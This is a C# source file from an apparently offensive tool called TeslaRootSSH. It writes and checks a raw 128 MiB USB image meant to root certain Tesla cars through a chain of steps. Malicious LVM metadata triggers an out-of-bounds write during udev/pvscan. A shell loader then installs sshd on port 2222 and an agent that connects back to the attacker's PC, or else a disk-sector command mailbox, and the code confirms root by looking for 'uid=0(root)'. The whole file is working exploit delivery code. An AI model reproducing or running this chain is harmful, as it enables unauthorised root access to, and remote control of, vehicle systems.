using System;
using System.IO;
using System.Runtime.InteropServices;

namespace TeslaRootSSH;

// LVM trigger chain for 300.12 (AMD) cars: write a whole-disk 128 MiB image
// (B_66030 malicious PV metadata + the LBA 131072 root agent).
//
// Unlike UsbDisk (200.x REMOVE_CMD, which writes only 512 bytes in the last
// sector), this is a whole-disk write and wipes the USB drive.
// The image is built by scripts/lvm_usb.py --build --ips "<PC IP>" (includes REV_HOSTS).
// Car-side chain: udev -> lvm pvscan -> the /bin/sh loader at LBA0 ->
//   dd skip=131072 count=16 | /bin/sh -> installs sshd:2222 + revwatch
//   reverse-connects to PC:2222 -> tunnel mapped to local 2200.
public static class LvmDisk
{
    public const long ImageSize = 128L * 1024 * 1024;
    public const int BlobBytes = 10752;          // LBA 0..20
    public const int AgentLba = 131072;          // at 64 MiB
    public const int AgentBytes = 8192;          // 16 sectors

    // Default on-disk location of the image (matches lvm_usb.py's appdata_dir())
    public static string ImagePath =>
        Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData),
                     "TeslaRootSSH", "lvm_B_66030_usb.img");

    public static UsbDisk.OpResult Inspect(int index)
    {
        var r = new UsbDisk.OpResult();
        var h = UsbDisk.CreateFileW(UsbDisk.Dev(index), UsbDisk.GENERIC_READ,
                                    UsbDisk.FILE_SHARE_READ | UsbDisk.FILE_SHARE_WRITE,
                                    IntPtr.Zero, UsbDisk.OPEN_EXISTING, 0, IntPtr.Zero);
        if (h == new IntPtr(-1)) { r.Win32 = Marshal.GetLastWin32Error(); r.Msg = "Cannot open disk: " + UsbDisk.Win32Text(r.Win32); return r; }
        try
        {
            long len = UsbDisk.DiskLength(h);
            if (len <= 0) { r.Msg = "Cannot read disk size"; return r; }
            r.DiskLength = len; r.BytesPerSector = UsbDisk.QueryBytesPerSector(h);
            if (len < ImageSize)
            {
                r.Ok = true; r.Msg = $"USB drive is only {len / 1024 / 1024} MiB (< 128 MiB), not an LVM trigger drive";
                return r;
            }
            var blob = new byte[BlobBytes];
            if (!UsbDisk.ReadAt(h, 0, BlobBytes, blob, out int e))
            { r.Win32 = e; r.Msg = "Readback of LBA0 failed: " + UsbDisk.Win32Text(e); return r; }
            var agent = new byte[AgentBytes];
            if (!UsbDisk.ReadAt(h, (long)AgentLba * 512, AgentBytes, agent, out int e2))
            { r.Win32 = e2; r.Msg = "Readback of LBA 131072 failed: " + UsbDisk.Win32Text(e2); return r; }

            // LBA0 is the /bin/sh loader ("#!/bin/sh"); the 1-byte marker at LBA 131329
            // is written by the loader's `printf L | dd of=$D bs=512 seek=131329`
            // (0x4C='L' means the loader ran).
            string head = System.Text.Encoding.ASCII.GetString(blob, 0, 16);
            bool isLvm = head.StartsWith("#!/bin/sh");
            string ag = System.Text.Encoding.ASCII.GetString(agent, 0, 9);
            string agTxt = System.Text.Encoding.ASCII.GetString(agent);
            bool isSector = agTxt.Contains("skip=131200") && agTxt.Contains("seek=131264");
            // Raw disk I/O must be sector-aligned: read a whole 512-byte sector and check its first byte (reading 1 byte gives ERROR_INVALID_PARAMETER)
            var msec = new byte[512];
            bool gotMark = UsbDisk.ReadAt(h, 131329L * 512, 512, msec, out _);
            string marker = !gotMark ? ""
                : (msec[0] == 0x4C ? "(loader has run: LBA 131329 marker=0x4C, the out-of-bounds write hit cmd->filter)"
                                   : $"(car never ran this drive: LBA 131329 marker=0x{msec[0]:X2}, not 0x4C, so chip/pe mismatch or udev never started pvscan; see esp32/README.md)");
            r.Ok = true;
            r.Msg = (isLvm ? "LBA0 is the LVM loader, " : "LBA0 is not the LVM loader, ")
                  + (isSector ? "LBA 131072 is the sector-mailbox agent (no network needed)." : (ag == "#!/bin/sh" ? "LBA 131072 is the SSH reverse-connect agent." : "LBA 131072 has no agent."))
                  + marker;
            if (isSector)
            {
                // Sector mailbox: 131200 command area / 131264 output area (16 KiB) / 131328 status area
                var cmdSec = new byte[512];
                if (UsbDisk.ReadAt(h, 131200L * 512, 512, cmdSec, out _))
                    r.Msg += "\nCommand area 131200: " + Clean(System.Text.Encoding.UTF8.GetString(cmdSec)).Replace("\n", " | ");
                var outSec = new byte[32 * 512];
                if (UsbDisk.ReadAt(h, 131264L * 512, outSec.Length, outSec, out _))
                {
                    string o = Clean(System.Text.Encoding.UTF8.GetString(outSec));
                    if (o.Length > 0) r.Msg += "\nOutput area 131264:\n" + (o.Length > 1200 ? o.Substring(0, 1200) : o);
                }
                var statSec = new byte[512];
                if (UsbDisk.ReadAt(h, 131328L * 512, 512, statSec, out _))
                {
                    string st = Clean(System.Text.Encoding.UTF8.GetString(statSec));
                    if (st.Length > 0) r.Msg += "\nStatus 131328: " + st;
                }
                var outAll = new byte[32 * 512];
                if (UsbDisk.ReadAt(h, 131264L * 512, outAll.Length, outAll, out _)
                    && Clean(System.Text.Encoding.UTF8.GetString(outAll)).Contains("uid=0(root)"))
                    r.Msg += "\n✅ ROOT CONFIRMED: output area contains uid=0(root)";
                else if (msec[0] == 0x4C)
                    r.Msg += "\n⚠️ Loader ran but the output area is still empty: leave it in the car for 10+ seconds before removing; to change the command, use a new id (the id at 131200 must increase)";
            }
            return r;
        }
        finally { UsbDisk.CloseHandle(h); }
    }

    /// Sector text cleanup: NUL -> space, trim trailing whitespace
    private static string Clean(string t) => t.Replace('\0', ' ').TrimEnd();

    public static UsbDisk.OpResult Write(int index, byte[] image, bool allowSystem = false)
    {
        var r = new UsbDisk.OpResult();
        if (index == 0 && !allowSystem) { r.Msg = "Refusing to write disk 0 (system disk). Insert a USB drive and reselect."; return r; }
        if (image.Length != ImageSize) { r.Msg = $"Image size is {image.Length} bytes, expected {ImageSize} (128 MiB)"; return r; }

        var h = UsbDisk.CreateFileW(UsbDisk.Dev(index), UsbDisk.GENERIC_READ | UsbDisk.GENERIC_WRITE,
                                    UsbDisk.FILE_SHARE_READ | UsbDisk.FILE_SHARE_WRITE,
                                    IntPtr.Zero, UsbDisk.OPEN_EXISTING, UsbDisk.FILE_FLAG_WRITE_THROUGH, IntPtr.Zero);
        if (h == new IntPtr(-1)) { r.Win32 = Marshal.GetLastWin32Error(); r.Msg = "Cannot open disk: " + UsbDisk.Win32Text(r.Win32); return r; }
        UsbDisk.VolLock? vl = null;
        try
        {
            long len = UsbDisk.DiskLength(h);
            if (len <= 0) { r.Msg = "Cannot read disk size"; return r; }
            if (len < ImageSize) { r.Msg = $"USB drive is only {len / 1024 / 1024} MiB (< 128 MiB), too small for the LVM image"; return r; }
            long bs = UsbDisk.QueryBytesPerSector(h);
            r.BytesPerSector = bs; r.DiskLength = len;

            // A whole-disk write must also lock + dismount every volume on the disk first, or the raw write is rejected with ERROR_ACCESS_DENIED
            vl = UsbDisk.LockVolumesOnDisk(index);
            if (vl.Handles.Count < vl.CountOnDisk || vl.Failed)
            {
                r.Win32 = 5;
                r.Msg = "Cannot dismount the volumes on this disk before writing: " + (vl.Err.Length > 0 ? vl.Err : "unknown error")
                        + ". Close anything holding the drive (Explorer/antivirus), or right-click and eject the USB drive, then retry.";
                return r;
            }

            // Write sequentially in 4 MiB chunks (one 128 MiB WriteFile short-writes on some USB bridges)
            const int step = 4 * 1024 * 1024;
            for (int off = 0; off < image.Length; off += step)
            {
                int n = Math.Min(step, image.Length - off);
                var chunk = new byte[n];
                Array.Copy(image, off, chunk, 0, n);
                if (!UsbDisk.WriteAt(h, off, n, chunk, out int e))
                {
                    r.Win32 = e;
                    r.Msg = $"Sector write failed at offset {off}: " + UsbDisk.WriteFailText(e);
                    return r;
                }
            }
        }
        finally { UsbDisk.ReleaseVolumes(vl!); UsbDisk.CloseHandle(h); }

        // Close the handle, reopen, and verify by readback (only the two regions the car actually reads: LBA 0..20 and 8 KB from LBA 131072)
        var hv = UsbDisk.CreateFileW(UsbDisk.Dev(index), UsbDisk.GENERIC_READ,
                                     UsbDisk.FILE_SHARE_READ | UsbDisk.FILE_SHARE_WRITE,
                                     IntPtr.Zero, UsbDisk.OPEN_EXISTING, 0, IntPtr.Zero);
        if (hv == new IntPtr(-1))
        {
            r.Win32 = Marshal.GetLastWin32Error();
            r.Msg = "Write committed, but reopening for verification failed: " + UsbDisk.Win32Text(r.Win32);
            return r;
        }
        try
        {
            var blob = new byte[BlobBytes];
            if (!UsbDisk.ReadAt(hv, 0, BlobBytes, blob, out int e1))
            { r.Win32 = e1; r.Msg = "Write committed, but readback of LBA0 failed: " + UsbDisk.Win32Text(e1); return r; }
            var agent = new byte[AgentBytes];
            if (!UsbDisk.ReadAt(hv, (long)AgentLba * 512, AgentBytes, agent, out int e2))
            { r.Win32 = e2; r.Msg = "Write committed, but readback of LBA 131072 failed: " + UsbDisk.Win32Text(e2); return r; }

            for (int i = 0; i < BlobBytes; i++)
                if (blob[i] != image[i])
                { r.Msg = $"Readback verification failed: byte {i} of the LBA 0 region differs (read 0x{blob[i]:X2}, expected 0x{image[i]:X2}); try another USB drive"; return r; }
            int abase = AgentLba * 512;
            for (int i = 0; i < AgentBytes; i++)
                if (agent[i] != image[abase + i])
                { r.Msg = $"Readback verification failed: byte {i} of the LBA {AgentLba} agent differs (read 0x{agent[i]:X2}, expected 0x{image[abase + i]:X2}); try another USB drive"; return r; }

            r.Ok = true;
            r.Msg = $"Success: wrote the whole-disk 128 MiB LVM image (LBA 0 blob + LBA {AgentLba} agent); this wipes the USB drive's previous data.";
            return r;
        }
        finally { UsbDisk.CloseHandle(hv); }
    }
}
